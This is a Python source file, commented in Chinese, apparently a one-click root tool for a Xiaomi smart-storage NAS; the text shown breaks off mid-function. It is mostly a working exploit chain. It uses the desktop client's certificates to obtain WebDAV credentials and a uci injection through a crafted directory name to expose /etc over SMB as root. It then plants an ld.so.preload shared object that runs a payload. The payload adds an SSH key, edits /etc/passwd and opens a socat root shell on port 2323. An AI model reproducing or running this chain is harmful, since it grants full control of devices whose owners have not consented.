#!/usr/bin/env python3
"""
xiaomi-nas-root.py — 小米智能存储 (RP05, 固件 1.0.9.x) 一键获取 root
参照 kid0114/xiaomi-nas-ssh-root-tool 的使用形态，攻击链为本仓库研究的新链路（uci heredoc 注入）。

用法:
    python xiaomi-nas-root.py <NAS_IP>
    python xiaomi-nas-root.py <NAS_IP> --uid <米家数字UID>
    python xiaomi-nas-root.py <NAS_IP> --cert-dir "C:\\Users\\you\\AppData\\Local\\minasCert"

前置条件:
    1. 本机已安装"小米智能存储"桌面端并登录过 NAS（证书目录默认自动查找）
    2. 依赖: python3 (标准库), keystone-engine (pip install keystone-engine)

敏感信息说明:
    - 证书目录默认搜索常见路径; 找不到时用 --cert-dir 指定
    - WebDAV 密码自动经 mTLS 调 get_pool_info 获取, 不落盘
    - SSH 密钥: 若 ~/.ssh/id_ed25519_minas 不存在则现场生成, 私钥只写本机

攻击链 (三步):
    ① mTLS 证书 → get_pool_info 拿 WebDAV 凭据
    ② WebDAV MKCOL 换行目录名 + netshare/add_samba_account uci heredoc 注入
       → force user=root 的 SMB /etc 共享 (root 任意文件写)
    ③ /etc/ld.so.preload + aarch64 触发 .so (keystone 现场汇编)
       → cron 每分钟 root 任务执行 → 装 socat root shell(2323) + dropbear(22)
注: 本脚本不做持久化 (重启后 socat shell 与 dropbear 服务消失; SSH 公钥有意保留, 详见 USAGE.md)。
    覆盖 /etc/ld.so.preload 前先经共享读回原文件, 非空则备份, 触发与清理均优先恢复原内容;
    步骤②中途失败会输出带归属指纹的清理命令与本次临时口令, 不再无声遗留。
"""
import argparse
import base64
import hashlib
import json
import os
import re
import secrets
import shlex
import socket
import ssl
import subprocess
import sys
import time
import urllib.parse

SHELL_PORT = 2323

CERT_SEARCH = [
    os.path.expandvars(r"%LOCALAPPDATA%\minasCert") if os.name == "nt" else None,
    os.path.expanduser("~/AppData/Local/minasCert"),
    "/Applications/小米智能存储.app/Contents/Resources/extraResources/cert",
]

STEP = [0]


def log(kind, msg):
    colors = {"ok": "\033[32m", "warn": "\033[33m", "fail": "\033[31m", "info": ""}
    reset = "\033[0m"
    if kind == "step":
        STEP[0] += 1
        print("\n\033[1m[%02d] %s\033[0m" % (STEP[0], msg))
        return
    c = colors.get(kind, "")
    print("     %s%s: %s%s" % (c, kind.upper(), msg, reset))


def die(msg):
    log("fail", msg)
    sys.exit(1)


def find_cert_dir(explicit):
    if explicit:
        return explicit if os.path.isdir(explicit) else None
    for d in CERT_SEARCH:
        if d and os.path.isdir(d):
            pems = [f for f in os.listdir(d) if f.endswith("_cert.pem")]
            if pems:
                return d
    # broad search on windows
    for base in [os.path.expandvars(r"%LOCALAPPDATA%"), os.path.expandvars(r"%APPDATA%")]:
        if not base or "%" in base or not os.path.isdir(base):
            continue
        cand = os.path.join(base, "minasCert")
        if os.path.isdir(cand):
            return cand
    return None


def tls_context(ca, cert, key):
    """mTLS 用的 SSLContext: 信任 ca 里的 CA 链, 加载客户端证书与私钥。

    Python 3.13 起 create_default_context 默认带 VERIFY_X509_STRICT, 而小米 CA 不满足其中的
    RFC 5280 一致性要求（basicConstraints 没标 critical）, 每次握手都会失败。这里只关掉这一层
    检查: CA 链签名、有效期与主机名校验保持默认强度。
    """
    ctx = ssl.create_default_context(cafile=ca)
    ctx.verify_flags &= ~ssl.VERIFY_X509_STRICT
    ctx.load_cert_chain(cert, key)
    return ctx


class TruncatedResponse(OSError):
    """响应没收全, 连接就断了或不再有数据（见 _read_all）。"""


def _incomplete(raw, *, eof):
    """有明确长度或分块时检查完整边界，否则必须收到 EOF，超时和读取错误不能视为结束。"""
    head, sep, body = raw.partition(b"\r\n\r\n")
    if not sep:
        return True
    fields = head.split(b"\r\n", 1)[0].split(b" ", 2)      # HTTP/1.1 204 No Content
    if len(fields) >= 2 and fields[1] in (b"204", b"304"):  # 没有正文的成功状态
        return False
    length = re.search(br"(?im)^content-length:\s*(\d+)\s*$", head)
    if length:
        return len(body) < int(length.group(1))
    if re.search(br"(?im)^transfer-encoding:\s*chunked", head):
        pos = 0
        while True:
            end = body.find(b"\r\n", pos)
            if end < 0:
                return True
            try:
                size = int(body[pos:end].split(b";", 1)[0].strip(), 16)
            except ValueError:
                return True
            if size == 0:
                # 零块之后还可能有 trailer，最后的空行才是消息结束位置。
                return body.find(b"\r\n\r\n", end) < 0
            data_end = end + 2 + size
            if size < 0 or body[data_end:data_end + 2] != b"\r\n":
                return True
            pos = data_end + 2
    return not eof


def _read_all(sock, timeout):
    """读到对端关闭连接为止。收到的响应若按自身分帧确定没收全, 抛 TruncatedResponse
    说明读取是怎么结束的, 不把半截响应当作完整结果返回。"""
    chunks = []
    idle = 0
    ended = None
    eof = False
    sock.settimeout(timeout)
    while True:
        try:
            d = sock.recv(65536)
        except socket.timeout:
            # Connection: close 语义下服务器发完才关连接；超时多为网络慢，
            # 连续空转三次才放弃
            idle += 1
            if idle < 3:
                continue
            ended = "连续 %d 次等待超时" % idle
        except OSError as exc:
            ended = "%s: %s" % (type(exc).__name__, exc)
        else:
            if d:
                idle = 0
                chunks.append(d)
                continue
            eof = True
            ended = "对端关闭了连接"
        break
    raw = b"".join(chunks)
    if _incomplete(raw, eof=eof):
        raise TruncatedResponse("响应不完整, %s" % ended)
    return raw


class Nas:
    def __init__(self, ip, cert_dir):
        self.ip = ip
        self.cert_dir = cert_dir
        pems = [f for f in os.listdir(cert_dir) if f.endswith("_cert.pem")]
        if not pems:
            die("no *_cert.pem in %s" % cert_dir)
        self.base = pems[0][:-len("_cert.pem")]
        self.ca = os.path.join(cert_dir, "ca_chain.pem")
        self.cert = os.path.join(cert_dir, pems[0])
        self.key = os.path.join(cert_dir, self.base + "_private_key.pem")
        # 服务器 SNI：nas.<uid>.<did>.<角色>。角色段不在客户端证书里且证书 SAN 只精确匹配
        # 特定值（真机实测 .0 有效，.00/.2/.20/.1 均被拒），所以逐候选验证后取可用值。
        der = base64.b64decode(b"".join(
            open(self.cert, "rb").read().splitlines()[1:-1]))
        match = re.search(rb"nas\.[0-9]+\.[0-9a-f]+", der)
        if not match:
            die("cannot parse cert CN prefix")
        prefix = match.group(0).decode()
        self.sn = None
        last_error = None
        for role in ("0", "00", "1", "2", "20"):
            candidate = f"{prefix}.{role}"
            raw = None
            try:
                probe = tls_context(self.ca, self.cert, self.key)
                raw = socket.create_connection((ip, 443), timeout=8)
                with probe.wrap_socket(raw, server_hostname=candidate) as ps:
                    ps.sendall(b"")  # 握手成功即可
                self.sn = candidate
                break
            except Exception as exc:
                last_error = exc
                if raw is not None:
                    try:
                        raw.close()
                    except OSError:
                        pass
                continue
        if not self.sn:
            die("no working server CN (tried .0/.00/.1/.2/.20 suffixes; last error: %s)" % last_error)
        self.uid = self.sn.split(".")[1]
        self.ctx = tls_context(self.ca, self.cert, self.key)

    def https(self, path, body=None, timeout=15):
        raw = socket.create_connection((self.ip, 443), timeout=timeout)
        s = self.ctx.wrap_socket(raw, server_hostname=self.sn)
        if body is not None:
            if isinstance(body, (dict, list)):
                body = json.dumps(body).encode()
            elif isinstance(body, str):
                body = body.encode()
            req = ("POST %s HTTP/1.1\r\nHost: n\r\nConnection: close\r\n"
                   "Content-Type: application/json\r\nContent-Length: %d\r\n\r\n" % (path, len(body))).encode() + body
        else:
            req = ("GET %s HTTP/1.1\r\nHost: n\r\nConnection: close\r\n\r\n" % path).encode()
        s.sendall(req)
        try:
            return _read_all(s, timeout)  # bytes：chunked 长度是字节数，解码必须在解块之后
        finally:
            s.close()

    def json_body(self, resp):
        """按字节解码 chunked（长度行是字节数，先 decode 会错位），再解析 JSON。
        解析失败返回 {"raw": ..., "http_status": ...}（A4：调用方区分网络失败与业务失败）。"""
        if isinstance(resp, str):
            resp = resp.encode("utf-8", "surrogateescape")
        i = resp.find(b"\r\n\r\n")
        head, b = resp[:i], resp[i + 4:]
        status = head.split(b"\r\n")[0].decode("utf-8", "replace") if i >= 0 else ""
        if i >= 0 and b"chunked" in head.lower():
            out = b""
            while b:
                m = re.match(rb"([0-9a-fA-F]+)\r\n", b)
                if not m:
                    break
                size = int(m.group(1), 16)
                if size == 0:
                    break
                b = b[m.end():]
                out += b[:size]
                b = b[size + 2:]
            b = out
        text = b.decode("utf-8", "replace")
        try:
            parsed = json.loads(text.strip())
            if isinstance(parsed, dict):
                parsed["http_status"] = status.strip()
            return parsed
        except Exception:
            return {"raw": text[:200], "http_status": status.strip()}

    def webdav(self, method, path, body=None, auth=None, timeout=20):
        raw = socket.create_connection((self.ip, 5000), timeout=timeout)
        s = self.ctx.wrap_socket(raw, server_hostname=self.sn)
        hdrs = {"Host": "n", "Connection": "close"}
        if auth:
            hdrs["Authorization"] = auth
        if body is not None:
            if isinstance(body, str):
                body = body.encode()
            hdrs["Content-Length"] = str(len(body))
        req = "%s %s HTTP/1.1\r\n" % (method, path)
        req += "".join("%s: %s\r\n" % (k, v) for k, v in hdrs.items()) + "\r\n"
        s.sendall(req.encode())
        if body is not None:
            s.sendall(body)
        try:
            return _read_all(s, timeout).decode("utf-8", "replace")
        finally:
            s.close()


def build_trigger_so(path_out):
    """assemble minimal aarch64 ET_DYN .so whose DT_INIT forks /bin/sh /etc/.rootpwn.sh"""
    try:
        from keystone import Ks, KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN
    except ImportError:
        die("keystone-engine missing: pip install keystone-engine")
    import struct

    ks = Ks(KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN)
    asm = (
        "init_fn:\n"
        "    mov x0, #17\n"
        "    mov x1, xzr\n"
        "    mov x2, xzr\n"
        "    mov x3, xzr\n"
        "    mov x4, xzr\n"
        "    mov x8, #220\n"
        "    svc #0\n"
        "    cbnz x0, done\n"
        "    adr x0, str_sh\n"
        "    adr x5, str_script\n"
        "    stp x0, x5, [sp, #-32]!\n"
        "    str xzr, [sp, #16]\n"
        "    mov x1, sp\n"
        "    mov x2, xzr\n"
        "    mov x8, #221\n"
        "    svc #0\n"
        "    mov x8, #93\n"
        "    mov x0, #127\n"
        "    svc #0\n"
        "done:\n"
        "    ret\n"
        "str_sh:\n"
        '    .ascii "/bin/sh\\0"\n'
        "str_script:\n"
        '    .ascii "/etc/.rootpwn.sh\\0"\n'
    )
    enc, cnt = ks.asm(asm)
    code = bytes(enc)

    NUM_PH = 2
    code_va = 0x1000
    data = bytearray(b"\x00" * 0x1000)
    data[code_va:code_va + len(code)] = code
    strtab_off = code_va + len(code)
    data += b"\x00"
    symtab_off = strtab_off + 1
    data += b"\x00" * 24
    dyn_off = symtab_off + 24

    dyn = b""
    dyn += struct.pack("<qQ", 12, code_va)      # DT_INIT
    dyn += struct.pack("<qQ", 5, strtab_off)    # DT_STRTAB
    dyn += struct.pack("<qQ", 6, symtab_off)    # DT_SYMTAB
    dyn += struct.pack("<qQ", 10, 1)            # DT_STRSZ
    dyn += struct.pack("<qQ", 11, 24)           # DT_SYMENT
    dyn += struct.pack("<qQ", 0, 0)             # DT_NULL
    data += dyn
    file_size = len(data)

    data[0:4] = b"\x7fELF"
    data[4] = 2
    data[5] = 1
    data[6] = 1
    struct.pack_into("<HHIQQQIHHHHHH", data, 16, 3, 0xB7, 1, 0, 64, 0, 0, 64, 56, NUM_PH, 0, 0, 0)

    def phdr(off, p_type, flags, off_in_file, filesz):
        data[off:off + 56] = struct.pack("<IIQQQQQQ", p_type, flags, off_in_file, off_in_file,
                                         off_in_file, filesz, filesz, 0x1000)

    phdr(64, 1, 5, 0, file_size)
    phdr(120, 2, 4, dyn_off, len(dyn))
    open(path_out, "wb").write(bytes(data))
    return file_size


def _preload_first_line(bak_name):
    """payload/清理共用的 preload 解除逻辑。有备份时优先恢复原文件；仅当当前
    内容仍是本工具的布防标记 /etc/pwn.so 时才允许 rm——避免把已恢复的原文件
    当成布防残留删掉（并发触发与清理竞态下两个分支都可能执行）。"""
    if not bak_name:
        return "rm -f /etc/ld.so.preload"
    bak = shlex.quote("/etc/" + bak_name)
    return ("if [ -f %s ]; then mv -f %s /etc/ld.so.preload; "
            "elif [ \"$(cat /etc/ld.so.preload 2>/dev/null)\" = '/etc/pwn.so' ]; "
            "then rm -f /etc/ld.so.preload; fi" % (bak, bak))


def _payload_script(pubkey, shell_port, bak_name):
    """root payload。首行解除 preload 布防并恢复备份（即使清理永远没跑，原
    /etc/ld.so.preload 也在触发后一分钟内回到原状）。"""
    return "\n".join([
        "#!/bin/sh",
        _preload_first_line(bak_name),
        "echo \"PWN $(date) uid=$(id -u)\" >> /etc/.rootpwn.log",
        "mkdir -p /home/rootx/.ssh /etc/dropbear",
        "grep -q minas-root /home/rootx/.ssh/authorized_keys 2>/dev/null || echo '" + pubkey + "' >> /home/rootx/.ssh/authorized_keys",
        "grep -q minas-root /etc/dropbear/authorized_keys 2>/dev/null || echo '" + pubkey + "' >> /etc/dropbear/authorized_keys",
        "chmod 700 /home/rootx/.ssh /etc/dropbear",
        "chmod 600 /home/rootx/.ssh/authorized_keys /etc/dropbear/authorized_keys",
        "sed -i 's#^root:x:0:0:root:/root:#root:x:0:0:root:/home/rootx:#' /etc/passwd 2>/dev/null",
        "systemctl start dropbear.socket 2>/dev/null",
        "pgrep -f TCP-LISTEN:%d >/dev/null || nohup socat TCP-LISTEN:%d,reuseaddr,fork EXEC:\"/bin/bash -li\",pty,stderr,setsid,sigint,sane >/dev/null 2>&1 &" % (shell_port, shell_port),
        "logger -t rootpwn root-shell-enabled",
    ])


def ssh_key_path():
    p = os.path.expanduser("~/.ssh/id_ed25519_minas")
    os.makedirs(os.path.dirname(p), exist_ok=True)
    if not os.path.exists(p):
        try:
            r = subprocess.run(["ssh-keygen", "-t", "ed25519", "-f", p, "-N", "", "-C", "minas-root"],
                               capture_output=True)
        except FileNotFoundError:
            die("ssh-keygen 不可用：请安装/启用 OpenSSH 客户端后重跑"
                "（或手动生成 ed25519 密钥对 %s 与 %s.pub）" % (p, p))
        if r.returncode != 0:
            die("ssh-keygen failed: %s" % r.stderr.decode(errors="replace"))
        log("ok", "generated new key %s" % p)
    return p


def tcp_open(ip, port, timeout=3):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.close()
        return True
    except Exception:
        return False


NET_USE_TRANSIENT = (53, 67, 121)  # BAD_NETPATH / BAD_NET_NAME / SEM_TIMEOUT：共享暂不可见，可重试


def _net_use_mount(share, password, attempts=3, delay=5):
    """net use 挂载共享，失败时把 rc 与原始输出带出来。此前挂载失败被无视，
    随后的未认证 open 会以误导性的 errno（22/13）冒充真实原因（通常是 1219
    多凭据冲突）。set 接口在 smb_mgr 内已同步完成 restart，共享本应立即可见；
    53/67/121 视为时序残留短重试，1219/1326 等确定性失败立即报出。
    挂载超时转为 OSError——TimeoutExpired 不是 OSError，直接穿透会让
    main 的 except OSError 失效（口令不交代、清理不执行）。"""
    uid = share.rsplit("-", 1)[-1]
    result = None
    for _ in range(attempts):
        try:
            result = subprocess.run(["net", "use", share, "/user:u" + uid, password],
                                    capture_output=True, timeout=30)
        except subprocess.TimeoutExpired as exc:
            raise OSError("net use %s 超时（30s 无响应）：网络不通或服务器无响应" % share) from exc
        if result.returncode == 0:
            return result
        if result.returncode not in NET_USE_TRANSIENT:
            break
        time.sleep(delay)
    # subprocess.run 无 text=True：stderr/stdout 是 bytes，必须先拼接后整体解码
    # （曾因 bytes+str 直接 TypeError，且不被调用方的 except OSError 捕获）。
    detail = (result.stderr or b"") + b" " + (result.stdout or b"")
    try:
        detail = detail.decode("mbcs", "replace")  # Windows ANSI 代码页
    except LookupError:  # 非 Windows（含测试模拟 os.name="nt"）无 mbcs 编码
        detail = detail.decode("utf-8", "replace")
    text = " ".join(detail.split())[:300]
    hint = ""
    if result.returncode == 1219:
        hint = ("；同一 NAS 已存在其他凭据的会话（如已映射的网络盘 Z: 或桌面端占用）："
                "先 net use 查看现有连接，net use <连接> /delete 断开后重跑")
    raise OSError("net use %s 失败 (rc=%d): %s%s"
                  % (share, result.returncode, text or "无输出", hint))


def _net_use_delete(share):
    """best-effort 断开 UNC 会话：收尾失败不能把 finally 之前的结果顶掉
    （TimeoutExpired 不是 OSError，必须显式捕获）。残留会话由系统超时回收。"""
    try:
        subprocess.run(["net", "use", share, "/delete"], capture_output=True, timeout=30)
    except (OSError, subprocess.TimeoutExpired):
        pass


def _posix_unmount(mnt):
    """best-effort 卸载并清理挂载点，任何收尾异常都吞掉（理由同 _net_use_delete）。"""
    try:
        subprocess.run(["umount", mnt], capture_output=True, timeout=30)
    except (OSError, subprocess.TimeoutExpired):
        pass
    try:
        os.rmdir(mnt)
    except OSError:
        pass


def _smb_write_file(share, name, data, password):
    """经 root SMB 共享写文件（WebDAV 拒绝 /etc，实测 451）。Windows 用 net use 挂载；
    POSIX 挂 cifs 失败则报错让用户手动处理。幂等：重复挂载无妨。"""
    path = share + "\\" + name
    if os.name == "nt":
        # 先尝试直接写（Windows 对 UNC 路径可用已存凭据）
        try:
            with open(path, "wb") as f:
                f.write(data)
            return
        except OSError:
            pass
        # 未认证：挂载共享（用户 u<uid>，密码为步骤②创建共享时设置的）
        _net_use_mount(share, password)
        try:
            with open(path, "wb") as f:
                f.write(data)
        finally:
            _net_use_delete(share)
        return
    # POSIX: 尝试 cifs 挂载（多数发行版需 cifs-utils）
    import tempfile
    mnt = tempfile.mkdtemp()
    uid = share.rsplit("-", 1)[-1]
    try:
        res = subprocess.run(["mount", "-t", "cifs", share, mnt,
                              "-o", "username=u{},".format(uid) + "password=" + password],
                             capture_output=True, timeout=30)
    except subprocess.TimeoutExpired as exc:
        raise OSError("cifs mount 超时（30s 无响应）: %s (请手动挂载后重试)" % share) from exc
    if res.returncode != 0:
        raise OSError("cifs mount failed: %s (请手动挂载 %s 后重试)" %
                      (res.stderr.decode(errors="replace")[:200], share))
    try:
        with open(os.path.join(mnt, name), "wb") as f:
            f.write(data)
    finally:
        _posix_unmount(mnt)


def _smb_read_file(share, name, password):
    """经 root SMB 共享读文件。已认证前提下文件不存在返回 None（必须与"未认证读
    失败"区分：挂载未成功时绝不能把读取失败当成文件不存在）。挂载逻辑与
    _smb_write_file 保持一致，不复用以免改动真机验证过的写入路径。"""
    path = share + "\\" + name

    def _read():
        with open(path, "rb") as f:
            return f.read()

    if os.name == "nt":
        try:
            return _read()
        except OSError:
            pass
        _net_use_mount(share, password)
        try:
            # 挂载成功后的 FileNotFoundError 才是可信的"文件不存在"
            try:
                return _read()
            except FileNotFoundError:
                return None
        finally:
            _net_use_delete(share)
    # POSIX：mount rc!=0 直接抛错，成功挂载后的不存在才可信
    import tempfile
    mnt = tempfile.mkdtemp()
    uid = share.rsplit("-", 1)[-1]
    try:
        res = subprocess.run(["mount", "-t", "cifs", share, mnt,
                              "-o", "username=u{},".format(uid) + "password=" + password],
                             capture_output=True, timeout=30)
    except subprocess.TimeoutExpired as exc:
        os.rmdir(mnt)
        raise OSError("cifs mount 超时（30s 无响应）: %s (请手动挂载后重试)" % share) from exc
    if res.returncode != 0:
        os.rmdir(mnt)
        raise OSError("cifs mount failed: %s (请手动挂载 %s 后重试)" %
                      (res.stderr.decode(errors="replace")[:200], share))
    try:
        try:
            with open(os.path.join(mnt, name), "rb") as f:
                return f.read()
        except FileNotFoundError:
            return None
    finally:
        _posix_unmount(mnt)


class SmbSetupError(RuntimeError):
    """SMB state could not be verified; never guess an account ID or retry a write.

    cleanup 携带失败时已落地的本运行产物，供 main 落盘手动清理：
    None = 尚未创建任何东西；("staging", weird_name) = 仅暂存目录；
    ("added", weird_name, smb_id, password) = 临时账号已提交（注入共享随之生效）。"""

    def __init__(self, msg, cleanup=None):
        super().__init__(msg)
        self.cleanup = cleanup


def _smb_id(value):
    if type(value) not in (int, str) or str(value) not in ("1", "2"):
        raise SmbSetupError("SMB 返回了无效的账号 ID，停止以保护原有配置")
    return str(value)


def _smb_call(nas, operation, body, timeout=15, allowed=(0,)):
    try:
        response = nas.json_body(nas.https("/cgi-bin/luci/netshare/" + operation,
                                           body, timeout=timeout))
    except OSError as exc:
        raise SmbSetupError("%s 网络异常（%s）；停止，不自动重试写入" %
                            (operation, type(exc).__name__)) from exc
    # 不打印响应原文：账号列表及错误响应可能带密码。
    if (not isinstance(response, dict) or
            not re.match(r"^HTTP/\d(?:\.\d)? 2\d\d(?: |$)", response.get("http_status", "")) or
            type(response.get("code")) is not int):
        raise SmbSetupError("%s 响应不完整或 HTTP 失败；停止，不将缺失 code 视为成功" % operation)
    if response["code"] == 2509:
        raise SmbSetupError("%s: 该账号已存在（2509）；保留原账号和共享配置，不尝试覆盖" % operation)
    if response["code"] not in allowed:
        raise SmbSetupError("%s failed (code=%d)；停止，不尝试修改其他账号" %
                            (operation, response["code"]))
    return response


def _smb_accounts(nas):
    response = _smb_call(nas, "get_samba_account", {})
    data = response.get("data")
    entries = data.get("account") if isinstance(data, dict) else None
    if not isinstance(entries, list):
        raise SmbSetupError("SMB 账号列表缺失或格式错误，停止以保护原有配置")
    accounts = {}
    for entry in entries:
        if not isinstance(entry, dict):
            raise SmbSetupError("SMB 账号记录格式错误")
        id = _smb_id(entry.get("id"))
        dirs = entry.get("share_dir")
        if (id in accounts or not isinstance(entry.get("username"), str) or
                not isinstance(entry.get("password"), str) or
                not isinstance(dirs, list) or len(dirs) != 1 or not isinstance(dirs[0], str) or
                str(entry.get("status")) not in ("0", "1")):
            raise SmbSetupError("SMB 账号记录不完整或 ID 重复，停止以保护原有配置")
        accounts[id] = dict(entry, id=id, status=str(entry["status"]))
    return accounts


def _verify_smb_created(nas, original, id, username, password, path):
    accounts = _smb_accounts(nas)
    if (set(accounts) != set(original) | {id} or
            any(accounts.get(key) != entry for key, entry in original.items())):
        raise SmbSetupError("SMB 原有配置发生变化；停止，不覆盖或清理任何已有记录")
    created = accounts.get(id)
    if (id in original or created is None or created["username"] != username or
            created["password"] != password or created["share_dir"] != [path] or
            created["status"] != "1"):
        raise SmbSetupError("无法确认本次新建的 SMB 账号及共享；停止，不猜测 ID 或继续设置")
    return created


def _setup_smb_share(nas, auth):
    """只在空闲槽位新建本次临时账号；已有账号、密码、路径和启停状态均不复用。
    MKCOL 成功后的每一步失败都通过 SmbSetupError.cleanup 携带清理上下文
    （staging 目录 / 已提交的临时账号），由 main 落盘手动清理，不无声遗留。"""
    if not re.fullmatch(r"[0-9]+", nas.uid) or nas.uid != nas.sn.split(".")[1]:
        raise SmbSetupError("SMB UID 必须与认证证书一致，停止以保护其他用户配置")
    username = "u" + nas.uid
    original = _smb_accounts(nas)
    if any(entry["username"].upper() == username.upper() for entry in original.values()):
        raise SmbSetupError("SMB 账号 %s 已存在；保留原密码和共享配置，停止，不复用已有账号" % username)
    # 固件 smb_get_id 只检查 _1：不存在选 1，否则选 2；它不会检查 _2 是否已占用。
    planned_id = "1" if "1" not in original else "2"
    if planned_id in original:
        raise SmbSetupError("SMB 账号槽位已满；保留原账号和共享配置，不覆盖 ID=%s" % planned_id)
    # get 只返回当前用户的账号；judge 另行检查其他 NAS 用户占用的同名账号。
    _smb_call(nas, "judge_samba_account", {"username": username})

    section = "%s_%s" % (username, planned_id)
    weird_name = (
        "M" + secrets.token_hex(15)[:29] + '\n"\n' +
        "set sambashare.%s.user_force=root\n" % section +
        "set sambashare.%s.create_mask=0644\n" % section +
        "set sambashare.%s.path=etc\n" % section +
        "set sambashare.%s.comment=" % section
    )
    # 独立随机目录，拒绝复用 405，避免清理上次运行或用户原有的目录。
    enc = urllib.parse.quote(weird_name, safe="")
    try:
        response = nas.webdav("MKCOL", "/pool0/data/" + enc + "/", auth=auth)
    except OSError as exc:
        # 请求可能已送达但应答丢失: 不复用目录, 也不留下无上下文的异常堆栈
        raise SmbSetupError("SMB staging MKCOL 网络异常（%s）；停止，不复用已有目录" % exc) from exc
    if not response.split("\r\n", 1)[0].startswith("HTTP/1.1 201 "):
        raise SmbSetupError("SMB staging MKCOL 未返回 201，停止，不复用已有目录")
    weird_real = "/home/%s/pool0/data/%s" % (username, weird_name)
    password = "Rp!" + secrets.token_urlsafe(12)
    # stage 划定清理边界：staging=仅暂存目录；added=临时账号已提交（add 的网络
    # 失败无法区分服务端是否已落地，一律按已建处理——清理有指纹门，误判只会 SKIP）
    stage = ["staging", weird_name]
    try:
        if _smb_accounts(nas) != original:
            raise SmbSetupError("SMB 配置在预检后发生变化；停止，未新增账号")
        stage = ["added", weird_name, planned_id, password]
        result = _smb_call(nas, "add_samba_account", {
            "username": username, "password": password, "share_dir": [weird_real],
        }, timeout=60, allowed=(0, 2502))
        created = _verify_smb_created(nas, original, planned_id, username, password, weird_real)
        actual_id = created["id"]
        stage = ["added", weird_name, actual_id, password]
        data = result.get("data")
        if data is not None:
            if not isinstance(data, dict) or _smb_id(data.get("id")) != actual_id:
                raise SmbSetupError("SMB 新增返回的 ID 与读回记录不符；停止，不设置或删除任何账号")
        if result["code"] == 2502:
            log("warn", "add_samba_account code=2502；已读回确认本次新建 ID=%s，再修复共享路径" % actual_id)
        else:
            log("ok", "SMB 临时账号已新建并核对 ID=%s" % actual_id)
        _smb_call(nas, "set_samba_account", {
            "id": actual_id, "username": username, "password": password, "share_dir": ["/etc"],
        }, timeout=120)
        _verify_smb_created(nas, original, actual_id, username, password, "/etc")
    except SmbSetupError as exc:
        if exc.cleanup is None:
            exc.cleanup = tuple(stage)
        raise
    return actual_id, weird_name, password


def _fingerprint_check(section, smb_password):
    """口令指纹校验：归属锚点。明文口令不进任何清理命令。"""
    fingerprint = hashlib.sha256(smb_password.encode()).hexdigest()
    return '[ "$(printf \'%s\' "$(uci -q get sambauser.%s.passwd)" | ' \
           'sha256sum | cut -d \' \' -f 1)" = %s ]' % ("%s", section, fingerprint)


def _smb_removal_chain(section, uid):
    """指纹门内执行：删除注入共享、临时账号、精确匹配的系统用户并重启 smb。"""
    return ("uci delete sambashare.%s && uci commit sambashare && "
            "uci delete sambauser.%s && uci commit sambauser && "
            "sed -i '/^sambau%s:/d' /etc/passwd /etc/shadow && "
            "(nas call smb_mgr.sh restart 2>/dev/null || systemctl restart smb nmb 2>/dev/null)"
            ) % (section, section, uid)


def _disarm_command(uid, weird_name, smb_id, smb_password, preload="keep", bak=None):
    """清理命令（成功与失败路径共用）。覆盖：preload（按状态处理）、payload 文件、
    staging 怪名目录、注入的 samba 共享与系统用户。authorized_keys 有意保留（SSH 认证通道）。

    preload: "keep"=本运行尚未布防 /etc/ld.so.preload，完全不触碰它；
             "remove"=已布防且布防前确认原文件不存在/为空（直接删除）；
             "restore"=已布防且原文件已备份到 /etc/<bak>（优先恢复备份；仅当当前
             内容仍是本工具的布防标记时才允许 rm，防止误删已恢复的原文件）。
    staging 目录由本运行 MKCOL 201 确认新建（随机名），无条件精确清除；
    samba 记录仍按 uci 全字段 + 口令指纹归属核对，不通过则 SMB_CLEAN_SKIP。"""
    if not re.fullmatch(r"[0-9]+", uid):
        raise ValueError("invalid cleanup UID")
    smb_id = _smb_id(smb_id)
    section = "u%s_%s" % (uid, smb_id)
    # ID 仍相同不等于仍属本次运行。核对口令指纹和当前配置，变化时不删记录。
    expected = {
        "sambauser.%s.id" % section: smb_id,
        "sambauser.%s.user" % section: "u" + uid,
        "sambauser.%s.name" % section: "u" + uid,
        "sambauser.%s.dirs" % section: "/etc",
        "sambauser.%s.status" % section: "1",
        "sambashare.%s.name" % section: "etc-" + uid,
        "sambashare.%s.path" % section: "/etc",
        "sambashare.%s.users" % section: "sambau" + uid,
        "sambashare.%s.user_force" % section: "root",
    }
    checks = ['[ "$(uci -q get %s)" = %s ]' % (key, shlex.quote(value))
              for key, value in expected.items()]
    checks.append(_fingerprint_check(section, smb_password))
    staging = shlex.quote("/home/u%s/pool0/data/%s" % (uid, weird_name))
    if preload == "restore":
        if not bak:
            raise ValueError("restore mode requires a backup file name")
        prefix = (_preload_first_line(bak) +
                  "; rm -f /etc/pwn.so /etc/.rootpwn.sh /etc/.rootpwn.log")
    elif preload == "remove":
        prefix = "rm -f /etc/ld.so.preload /etc/pwn.so /etc/.rootpwn.sh /etc/.rootpwn.log"
    elif preload == "keep":
        prefix = "rm -f /etc/pwn.so /etc/.rootpwn.sh /etc/.rootpwn.log"
        if bak:
            # keep 模式下原 preload 未被触碰，备份只是冗余副本，一并清掉
            prefix += " " + shlex.quote("/etc/" + bak)
    else:
        raise ValueError("invalid preload mode: %r" % (preload,))
    return ("%s; rm -rf %s; "
            "if %s; then "
            "if %s; "
            "then echo CLEAN_OK; else echo SMB_CLEAN_FAILED; fi; "
            "else echo SMB_CLEAN_SKIP; fi"
            ) % (prefix, staging, " && ".join(checks), _smb_removal_chain(section, uid))


def _disarm_setup(uid, weird_name, smb_id, smb_password):
    """步骤②中途失败的清理命令（此阶段尚无 root 通道，命令会落盘为手动清理脚本）。
    与 _disarm_command 的差别：只锚定 sambauser 归属（ID/用户名/口令指纹）——
    set_samba_account 未确认完成时 sambashare 的 path/name 状态未知，不能拿
    假设值做核对；指纹不匹配整体 SMB_CLEAN_SKIP。不触碰 /etc 下任何文件：
    本阶段 payload 从未写入。"""
    if not re.fullmatch(r"[0-9]+", uid):
        raise ValueError("invalid cleanup UID")
    smb_id = _smb_id(smb_id)
    section = "u%s_%s" % (uid, smb_id)
    checks = [
        '[ "$(uci -q get sambauser.%s.id)" = %s ]' % (section, shlex.quote(smb_id)),
        '[ "$(uci -q get sambauser.%s.user)" = %s ]' % (section, shlex.quote("u" + uid)),
        '[ "$(uci -q get sambauser.%s.name)" = %s ]' % (section, shlex.quote("u" + uid)),
    ]
    checks.append(_fingerprint_check(section, smb_password))
    staging = shlex.quote("/home/u%s/pool0/data/%s" % (uid, weird_name))
    return ("rm -rf %s; "
            "if %s; then "
            "if %s; "
            "then echo CLEAN_OK; else echo SMB_CLEAN_FAILED; fi; "
            "else echo SMB_CLEAN_SKIP; fi"
